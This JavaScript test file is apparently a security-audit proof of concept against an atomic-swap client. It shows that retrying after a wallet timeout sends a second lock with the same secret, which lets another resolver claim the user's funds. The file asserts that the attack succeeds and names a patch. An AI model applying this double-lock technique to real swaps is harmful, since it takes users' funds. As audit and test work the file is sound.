// PoC 4 (High). One secret must never back two first locks (R-10). The retry guard in takeQuote
// looks only for a MINED earlier lock (Locked events on Ethereum, open locks on IceRoot). When the
// wallet broadcast the first lock and then reported an error (an RPC timeout after sending is
// common), the page resets the swap (web/app.mjs take(): no userLock, no userLockTx) and the user
// takes again, here another resolver's quote. The first lock is still in the mempool, findOwnLock
// does not see it, and a second lock with the SAME hash lock goes out. Both land.
// The first lock's resolver (A) never needs to lock anything: once the user claims B's lock (which
// reveals the secret), A claims the user's first lock with that secret. The user paid twice and
// received once.
// Asserts the attack SUCCEEDS on r10 (patch 04 makes the retry refuse while a lock may be pending).
import { test } from "node:test";
import assert from "node:assert/strict";
import { startEvm, newSecret, ETH, sleep } from "../../test/helpers/resolver-harness.mjs";
import { takeQuote, hashLockOf } from "../../src/client/swap.mjs";
import { DEFAULT_TIMING } from "../../src/protocol.mjs";
import { NATIVE } from "../../src/evm.mjs";
import { newBoardKey } from "../../src/board/nostr.mjs";

test("a retry after a wallet error sends a second lock with the same secret", async () => {
  const evm = await startEvm();
  try {
    const [user, resolverA, resolverB] = [evm.accounts[2], evm.accounts[3], evm.accounts[4]];
    const m = { market: { escrow: evm.escrow.address, evmChainId: 31337, iceGenesis: "00".repeat(32) }, timing: DEFAULT_TIMING, evmPub: evm.pub, fromBlock: 0, pool: { publish: async () => {} } };
    const { secret, hashLock } = newSecret();
    const request = { id: "11".repeat(32), side: "buy", rootAmount: (1000n * 10n ** 18n).toString(), userIce: "x", userEvm: user, token: NATIVE, escrow: evm.escrow.address, evmChainId: 31337, hashLock };
    const quote = (resolverEvm) => ({ ...request, requestId: request.id, resolverEvm, resolverIce: "y", tokenAmount: ETH.toString(), validUntil: Math.floor(Date.now() / 1000) + 300, id: resolverEvm, pubkey: "p" });
    const rec = { v: 1, id: request.id, side: "buy", secret, boardSecret: newBoardKey(), request, quotes: [quote(resolverA), quote(resolverB)], quote: null, notes: [] };
    assert.equal(hashLockOf(secret), hashLock);

    // The wallet: the first call broadcasts and then fails (as an RPC that times out after sending).
    const real = evm.wallet(2);
    let calls = 0;
    const wallet = {
      writeContract: async (args) => {
        calls++;
        const hash = await real.writeContract(args);
        if (calls === 1) throw Object.assign(new Error("request timed out"), { shortMessage: "request timed out" });
        return hash;
      },
    };
    const act = { pub: evm.pub, wallet, account: user };
    await evm.automine(false); // the first lock waits in the mempool, as on a real chain between blocks

    await assert.rejects(takeQuote(m, rec, rec.quotes[0], { evm: act }), /timed out/);
    // What the page does on that error (web/app.mjs, take()): nothing recorded as locked, so the
    // quote may be taken again.
    assert.ok(!rec.userLock && !rec.userLockTx);
    rec.quote = null;
    rec.state = "quoted";

    // The user takes B's quote. The first lock is still pending: the retry does not see it.
    let settled = false;
    const retry = takeQuote(m, rec, rec.quotes[1], { evm: act }).finally(() => (settled = true));
    retry.catch(() => {});
    while (calls < 2 && !settled) await sleep(20); // the second lock has been handed to the wallet
    await sleep(100);
    await evm.automine(true);
    while (!settled) {
      await evm.provider.request({ method: "evm_mine", params: [] });
      await sleep(50);
    }
    await retry;

    const locks = (await evm.locks({ sender: user })).filter((l) => l.hashLock === `0x${hashLock}`);
    assert.equal(locks.length, 2, "two locks with one secret");
    const toA = locks.find((l) => l.recipient.toLowerCase() === resolverA.toLowerCase());
    assert.ok(toA, "one of them for resolver A, which the swap no longer follows");

    // B locks ROOT, the user claims it on IceRoot: the secret is public. A, which locked nothing,
    // claims the user's first lock with it.
    const before = await evm.balance(resolverA);
    await evm.escrow.as(3).write("claim", [toA.lockId, `0x${secret}`]);
    const after = await evm.balance(resolverA);
    assert.ok(after - before > (ETH * 99n) / 100n, "resolver A took the user's first lock without giving anything");
    console.log(`user locked ${locks.length} x 1 ETH with one secret; resolver A claimed one without locking ROOT`);
  } finally {
    await evm.automine(true).catch(() => {});
    evm.close();
  }
});
